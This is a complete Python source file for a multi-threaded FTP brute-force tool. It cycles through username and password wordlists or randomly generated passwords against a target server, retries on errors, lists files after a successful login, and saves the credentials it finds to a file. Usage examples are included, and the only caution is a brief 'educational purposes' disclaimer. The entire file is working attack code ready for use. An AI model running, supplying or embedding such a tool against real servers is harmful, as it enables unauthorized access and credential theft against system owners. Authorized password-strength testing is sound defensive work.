#!/usr/bin/env python3
"""
FTP Brute Force Tool - Advanced Version
=======================================

An advanced FTP brute-forcing script that supports:
- Username lists and password lists
- Dynamic password generation
- Multi-threading for faster attacks
- Retry mechanism with exponential backoff
- Progress tracking and statistics

DISCLAIMER: This tool is for educational and ethical hacking purposes only.
Unauthorized access to systems without permission is illegal.

Author: Educational Project
Date: 2026
"""

import ftplib
import argparse
import time
import sys
import threading
import queue
import random
import string
from typing import Optional, List, Tuple
from datetime import datetime


# Global variables for thread synchronization
print_lock = threading.Lock()
success_lock = threading.Lock()
success_found = threading.Event()
stats_lock = threading.Lock()

# Statistics
stats = {
    'tested': 0,
    'success': 0,
    'failed': 0,
    'errors': 0
}


def generate_passwords(length: int, count: int, 
                      use_lower: bool = True,
                      use_upper: bool = True,
                      use_digits: bool = True,
                      use_special: bool = False) -> List[str]:
    """
    Generate random passwords with specified characteristics.
    
    Args:
        length: Password length
        count: Number of passwords to generate
        use_lower: Include lowercase letters
        use_upper: Include uppercase letters
        use_digits: Include digits
        use_special: Include special characters
    
    Returns:
        List of generated passwords
    """
    charset = ""
    if use_lower:
        charset += string.ascii_lowercase
    if use_upper:
        charset += string.ascii_uppercase
    if use_digits:
        charset += string.digits
    if use_special:
        charset += string.punctuation
    
    if not charset:
        charset = string.ascii_lowercase + string.digits
    
    passwords = []
    for _ in range(count):
        password = ''.join(random.choice(charset) for _ in range(length))
        passwords.append(password)
    
    return passwords


def save_successful_login(hostname: str, username: str, password: str) -> None:
    """
    Thread-safe function to save successful login credentials.
    
    Args:
        hostname: The FTP server hostname
        username: The successful username
        password: The successful password
    """
    with success_lock:
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        with open("successful_logins.txt", "a") as f:
            f.write(f"[{timestamp}] {hostname} | {username}:{password}\n")
        
        with print_lock:
            print(f"\n{'='*60}")
            print(f"[+] SUCCESS! Credentials saved!")
            print(f"    Time: {timestamp}")
            print(f"    Host: {hostname}")
            print(f"    Username: {username}")
            print(f"    Password: {password}")
            print(f"{'='*60}\n")


def update_stats(tested: int = 0, success: int = 0, failed: int = 0, errors: int = 0):
    """Thread-safe statistics update."""
    with stats_lock:
        stats['tested'] += tested
        stats['success'] += success
        stats['failed'] += failed
        stats['errors'] += errors


def attempt_login(hostname: str, port: int, username: str, password: str, 
                  timeout: int = 10) -> Tuple[bool, str]:
    """
    Attempt to login to FTP server with given credentials.
    
    Args:
        hostname: FTP server hostname or IP
        port: FTP server port
        username: Username to try
        password: Password to try
        timeout: Connection timeout in seconds
    
    Returns:
        Tuple of (success: bool, message: str)
    """
    try:
        ftp = ftplib.FTP(timeout=timeout)
        ftp.connect(hostname, port)
        ftp.login(username, password)

        
        # If we get here, login was successful
        message = f"Valid credentials: {username}:{password}"
        
        # Try to get additional info
        try:
            welcome = ftp.getwelcome()
            message += f" | Server: {welcome[:50]}"
        except:
            pass
        
        try:
            files = ftp.nlst()
            message += f" | Files: {len(files)}"
        except:
            pass
        
        ftp.quit()
        return True, message
        
    except ftplib.error_perm as e:
        # Permanent error (authentication failed)
        return False, f"Auth failed: {str(e)}"
        
    except ftplib.error_temp as e:
        # Temporary error (rate limit, etc.)
        raise  # Re-raise to trigger retry
        
    except Exception as e:
        raise  # Re-raise to trigger retry


def worker_thread(hostname: str, port: int, work_queue: queue.Queue, max_retries: int,
                  retry_delay: int, timeout: int, thread_id: int):
    """
    Worker thread function for processing login attempts.
    
    Args:
        hostname: FTP server hostname
        port: FTP server port
        work_queue: Queue containing (username, password) tuples
        max_retries: Maximum retry attempts
        retry_delay: Initial delay between retries
        timeout: FTP connection timeout
        thread_id: Thread identifier for logging
    """

    while not success_found.is_set():
        try:
            # Get work item with timeout to allow checking success flag
            username, password = work_queue.get(timeout=1)
        except queue.Empty:
            continue
        
        # Skip if success already found
        if success_found.is_set():
            work_queue.task_done()
            break
        
        # Retry mechanism with exponential backoff
        for attempt in range(max_retries):
            try:
                success, message = attempt_login(hostname, port, username, password, timeout)

                
                with print_lock:
                    update_stats(tested=1)
                    if success:
                        update_stats(success=1)
                        print(f"[T{thread_id}] [+] {message}")
                        save_successful_login(hostname, username, password)
                        success_found.set()
                    else:
                        update_stats(failed=1)
                        print(f"[T{thread_id}] [-] {username}:{password} - {message}")
                
                break  # No need to retry
                
            except Exception as e:
                if attempt < max_retries - 1:
                    delay = retry_delay * (2 ** attempt)  # Exponential backoff
                    with print_lock:
                        update_stats(errors=1)
                        print(f"[T{thread_id}] [!] Error (attempt {attempt + 1}/{max_retries}): {str(e)}")
                        print(f"[T{thread_id}] [!] Retrying in {delay}s...")
                    time.sleep(delay)
                else:
                    with print_lock:
                        update_stats(errors=1, tested=1)
                        print(f"[T{thread_id}] [!] Max retries reached for {username}:{password}")
        
        work_queue.task_done()


def load_wordlist(filepath: str) -> List[str]:
    """
    Load a wordlist from file.
    
    Args:
        filepath: Path to wordlist file
    
    Returns:
        List of words from file
    """
    try:
        with open(filepath, 'r', encoding='utf-8', errors='ignore') as f:
            return [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        print(f"[!] Error: File not found: {filepath}")
        sys.exit(1)
    except Exception as e:
        print(f"[!] Error reading file {filepath}: {str(e)}")
        sys.exit(1)


def advanced_brute_force(hostname: str, 
                        port: int,
                        username_file: Optional[str],
                        username: Optional[str],
                        password_file: Optional[str],
                        password_gen: Optional[dict],
                        threads: int,
                        max_retries: int,
                        retry_delay: int,
                        timeout: int,
                        stop_on_success: bool = True) -> None:
    """
    Perform advanced brute force attack on FTP server with multi-threading.
    
    Args:
        hostname: FTP server hostname or IP
        port: FTP server port
        username_file: Path to username list file (optional)
        username: Single username (optional)
        password_file: Path to password list file (optional)
        password_gen: Password generation config (optional)
        threads: Number of worker threads
        max_retries: Maximum retry attempts
        retry_delay: Initial retry delay
        timeout: FTP connection timeout
        stop_on_success: Stop all threads on first success
    """
    print(f"\n{'='*70}")
    print(f"FTP Brute Force Attack - Advanced Version")
    print(f"{'='*70}")
    print(f"Target: {hostname}:{port}")
    print(f"Threads: {threads}")
    print(f"Max retries: {max_retries}")
    print(f"Retry delay: {retry_delay}s (exponential backoff)")
    print(f"Timeout: {timeout}s")
    print(f"Stop on success: {'Yes' if stop_on_success else 'No'}")
    print(f"{'='*70}\n")

    
    # Prepare username list
    usernames = []
    if username_file:
        usernames = load_wordlist(username_file)
        print(f"[+] Loaded {len(usernames)} usernames from {username_file}")
    elif username:
        usernames = [username]
        print(f"[+] Using single username: {username}")
    else:
        print("[!] Error: No username or username file specified")
        sys.exit(1)
    
    # Prepare password list
    passwords = []
    if password_file:
        passwords = load_wordlist(password_file)
        print(f"[+] Loaded {len(passwords)} passwords from {password_file}")
    
    if password_gen:
        gen_passwords = generate_passwords(**password_gen)
        passwords.extend(gen_passwords)
        print(f"[+] Generated {len(gen_passwords)} passwords "
              f"(length: {password_gen['length']})")
    
    if not passwords:
        print("[!] Error: No passwords specified")
        sys.exit(1)
    
    total_combinations = len(usernames) * len(passwords)
    print(f"[+] Total combinations to test: {total_combinations}")
    print(f"[+] Starting attack...\n")
    
    # Create work queue
    work_queue = queue.Queue()
    
    # Populate queue with all combinations
    for user in usernames:
        for pwd in passwords:
            work_queue.put((user, pwd))
    
    # Create and start worker threads
    worker_threads = []
    start_time = time.time()
    
    for i in range(threads):
        t = threading.Thread(
            target=worker_thread,
            args=(hostname, port, work_queue, max_retries, retry_delay, timeout, i)
        )
        t.daemon = True
        t.start()
        worker_threads.append(t)

    
    # Monitor progress
    try:
        while not work_queue.empty() and not success_found.is_set():
            time.sleep(1)
            elapsed = time.time() - start_time
            with stats_lock:
                tested = stats['tested']
                rate = tested / elapsed if elapsed > 0 else 0
                remaining = total_combinations - tested
                eta = remaining / rate if rate > 0 else 0
                
                print(f"\r[*] Progress: {tested}/{total_combinations} "
                      f"({100*tested/total_combinations:.1f}%) | "
                      f"Rate: {rate:.1f} attempts/sec | "
                      f"ETA: {eta:.0f}s", end="", flush=True)
    
    except KeyboardInterrupt:
        print("\n\n[!] Attack interrupted by user")
        success_found.set()
    
    # Wait for queue to complete
    work_queue.join()
    
    # Wait for all threads to finish
    for t in worker_threads:
        t.join(timeout=2)
    
    # Final statistics
    elapsed = time.time() - start_time
    print(f"\n\n{'='*70}")
    print(f"Attack Summary")
    print(f"{'='*70}")
    print(f"Duration: {elapsed:.2f} seconds")
    print(f"Total tested: {stats['tested']}/{total_combinations}")
    print(f"Successful: {stats['success']}")
    print(f"Failed: {stats['failed']}")
    print(f"Errors: {stats['errors']}")
    print(f"Average rate: {stats['tested']/elapsed:.2f} attempts/second")
    print(f"{'='*70}\n")
    
    if stats['success'] == 0:
        print("[-] No valid credentials found.")
    
    return


def main():
    """Main function to parse arguments and start the attack."""
    parser = argparse.ArgumentParser(
        description="Advanced FTP Brute Force Tool - For Educational Purposes Only",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Single username with password list
  python advanced_ftp_brute.py -t 192.168.1.100 -u admin -p passwords.txt
  
  # Username list with password list, 10 threads
  python advanced_ftp_brute.py -t ftp.example.com -U users.txt -p passwords.txt --threads 10
  
  # Generate passwords dynamically
  python advanced_ftp_brute.py -t 192.168.1.100 -u admin --gen-length 6 --gen-count 10000
  
  # Full options
  python advanced_ftp_brute.py -t target.com -U users.txt -p passwords.txt \\
      --threads 20 --retries 5 --delay 2 --timeout 15
  
Disclaimer:
  This tool is for educational and authorized testing only.
  Unauthorized access to computer systems is illegal.
        """
    )
    
    # Target options
    parser.add_argument(
        "-t", "--target",
        required=True,
        help="Target FTP server hostname or IP address"
    )
    
    parser.add_argument(
        "--port",
        type=int,
        default=21,
        help="FTP server port (default: 21)"
    )
    
    # Username options (mutually exclusive)

    user_group = parser.add_mutually_exclusive_group(required=True)
    user_group.add_argument(
        "-u", "--username",
        help="Single username to test"
    )
    user_group.add_argument(
        "-U", "--userlist",
        help="File containing username list"
    )
    
    # Password options
    parser.add_argument(
        "-p", "--passlist",
        help="File containing password list"
    )
    
    # Password generation options
    parser.add_argument(
        "--gen-length",
        type=int,
        default=8,
        help="Length of generated passwords (default: 8)"
    )
    parser.add_argument(
        "--gen-count",
        type=int,
        default=0,
        help="Number of passwords to generate"
    )
    parser.add_argument(
        "--gen-lower",
        action="store_true",
        default=True,
        help="Use lowercase letters in generated passwords"
    )
    parser.add_argument(
        "--gen-upper",
        action="store_true",
        default=True,
        help="Use uppercase letters in generated passwords"
    )
    parser.add_argument(
        "--gen-digits",
        action="store_true",
        default=True,
        help="Use digits in generated passwords"
    )
    parser.add_argument(
        "--gen-special",
        action="store_true",
        default=False,
        help="Use special characters in generated passwords"
    )
    
    # Performance options
    parser.add_argument(
        "--threads",
        type=int,
        default=5,
        help="Number of concurrent threads (default: 5)"
    )
    parser.add_argument(
        "--retries",
        type=int,
        default=3,
        help="Maximum retry attempts (default: 3)"
    )
    parser.add_argument(
        "--delay",
        type=int,
        default=5,
        help="Initial retry delay in seconds (default: 5)"
    )
    parser.add_argument(
        "--timeout",
        type=int,
        default=10,
        help="FTP connection timeout (default: 10)"
    )
    parser.add_argument(
        "--continue",
        dest="continue_on_success",
        action="store_true",
        help="Continue testing even after finding valid credentials"
    )
    
    args = parser.parse_args()
    
    # Validate arguments
    if not args.passlist and args.gen_count == 0:
        print("[!] Error: Must specify either password list or password generation")
        sys.exit(1)
    
    if args.threads < 1:
        print("[!] Error: Thread count must be at least 1")
        sys.exit(1)
    
    # Prepare password generation config
    password_gen = None
    if args.gen_count > 0:
        password_gen = {
            'length': args.gen_length,
            'count': args.gen_count,
            'use_lower': args.gen_lower,
            'use_upper': args.gen_upper,
            'use_digits': args.gen_digits,
            'use_special': args.gen_special
        }
    
    # Validate port
    if args.port < 1 or args.port > 65535:
        print("[!] Error: Port must be between 1 and 65535")
        sys.exit(1)
    
    # Start the attack
    try:
        advanced_brute_force(
            hostname=args.target,
            port=args.port,
            username_file=args.userlist,
            username=args.username,
            password_file=args.passlist,
            password_gen=password_gen,
            threads=args.threads,
            max_retries=args.retries,
            retry_delay=args.delay,
            timeout=args.timeout,
            stop_on_success=not args.continue_on_success
        )
    except KeyboardInterrupt:
        print("\n[!] Attack interrupted. Exiting...")
        sys.exit(0)



if __name__ == "__main__":
    main()
